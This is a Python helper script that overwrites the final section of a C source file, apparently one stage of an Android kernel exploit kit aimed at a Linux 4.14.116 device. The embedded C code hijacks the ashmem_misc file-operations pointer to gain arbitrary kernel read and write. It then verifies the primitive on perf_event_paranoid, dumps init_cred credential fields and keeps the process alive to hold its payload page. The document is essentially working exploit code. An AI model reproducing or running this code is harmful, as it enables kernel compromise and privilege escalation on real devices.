import io
p = r'D:\AI Project\NOH-AN01-Kit\probe\stage5.c'
s = io.open(p, encoding='utf-8').read()
idx = s.index('  /* ---------- 阶段 5 判定：ashmem_misc.fops 劫持 + configfs kRead/kWrite ---------- */')
tail = '''  /* ---------- 阶段 5 判定：ashmem_misc.fops 劫持 + configfs kRead/kWrite ---------- */
  int pass = 0;
  int hfd = -1;
  int hijacked = 0, safe_exit = 0;
  {
    hfd = open("/dev/ashmem", O_RDWR | O_CLOEXEC);
    LOG("[*] hijack: open(/dev/ashmem) fd=%d errno=%d", hfd, errno);
    if (hfd >= 0) {
      char lbuf[64];
      memset(lbuf, 0, sizeof(lbuf));
      errno = 0;
      ssize_t kr = noh_kread(hfd, (uintptr_t)(g_text + OFF_LINUX_BANNER), lbuf, 40);
      LOG("[*] kread(linux_banner) ret=%zd errno=%d str='%.32s'", kr, errno, lbuf);
      int banner_ok = (kr == 40 && strncmp(lbuf, "Linux version 4.14.116", 23) == 0);
      uint64_t cur = 0;
      errno = 0;
      ssize_t r1 = noh_kread(hfd, binwrite_target, &cur, 8);
      hijacked = (r1 == 8 && cur == (uint64_t)fake_fops);
      LOG("[*] kread(ashmem_misc.fops slot) ret=%zd errno=%d value=%016llx expect=%016zx -> %s",
          r1, errno, (unsigned long long)cur, (size_t)fake_fops, hijacked ? "HIJACKED" : "MISMATCH");
      /* 尝试用 kwrite 还原全局 fops（未劫持时 pwrite 走真 ashmem fops → EINVAL，无害） */
      uint64_t real_fops = g_text + OFF_ASHMEM_FOPS;
      errno = 0;
      ssize_t w1 = noh_kwrite(hfd, binwrite_target, &real_fops, 8);
      int werr = errno;
      uint64_t back = 0;
      errno = 0;
      ssize_t r2 = noh_kread(hfd, binwrite_target, &back, 8);
      int restored = (r2 == 8 && back == real_fops);
      LOG("[*] restore ashmem_misc.fops: kwrite=%zd errno=%d kread=%zd value=%016llx %s",
          w1, werr, r2, (unsigned long long)back, restored ? "RESTORED" : "NOT_CONFIRMED");
      if (hijacked) {
        uint32_t pep = 0, pep3 = 0;
        errno = 0;
        ssize_t p1 = noh_kread(hfd, (uintptr_t)(g_text + 0x02d1a5f4ULL), &pep, 4);
        int e1 = errno;
        errno = 0;
        ssize_t p2 = noh_kwrite(hfd, (uintptr_t)(g_text + 0x02d1a5f4ULL), &pep, 4);
        int e2 = errno;
        errno = 0;
        ssize_t p3 = noh_kread(hfd, (uintptr_t)(g_text + 0x02d1a5f4ULL), &pep3, 4);
        int e3 = errno;
        LOG("[*] kwrite self-test perf_event_paranoid: read=%zd/%u(e%d) write=%zd(e%d) readback=%zd/%u(e%d)",
            p1, pep, e1, p2, e2, p3, pep3, e3);
        uint64_t ic[20];
        memset(ic, 0, sizeof(ic));
        ssize_t q1 = noh_kread(hfd, (uintptr_t)(g_text + OFF_INIT_CRED), ic, sizeof(ic));
        LOG("[*] init_cred kread=%zd usage=%llu uid=%llu cap_permitted=%016llx security=%016llx user_ns=%016llx",
            q1, (unsigned long long)(ic[0] & 0xffffffffULL), (unsigned long long)((ic[0] >> 32) & 0xffffffffULL),
            (unsigned long long)ic[6], (unsigned long long)ic[15], (unsigned long long)ic[17]);
        pass = (banner_ok && p2 == 4 && p3 == 4 && pep3 == pep);
      }
      /* 安全退出的判据：已确认还原；或 pread 走的是真 ashmem（r1==0）说明根本没被劫持 */
      safe_exit = restored || (r1 == 0);
      /* 注意：hfd 保持打开，绝不 lseek/close */
    } else {
      /* 打不开 /dev/ashmem：无法确认是否劫持成功；若之前刚写了 fops 则不能退出 */
      safe_exit = 1;
    }
  }
  LOG("[%s] stage5 %s", pass ? "+" : "-",
      pass ? "HIT: fops hijack + configfs kRead/kWrite OK" : "FAIL");
  LOG("==== stage5 end ====");
  if (g_logfd >= 0) close(g_logfd);
  if (!safe_exit) {
    LOG("[!] hijack state unconfirmed; keeping process alive to hold payload page");
    for (;;) sleep(600);
  }
  return pass ? 0 : 10;
}
'''
s = s[:idx] + tail
io.open(p, 'w', encoding='utf-8', newline='\n').write(s)
print('tail rewritten', len(s))
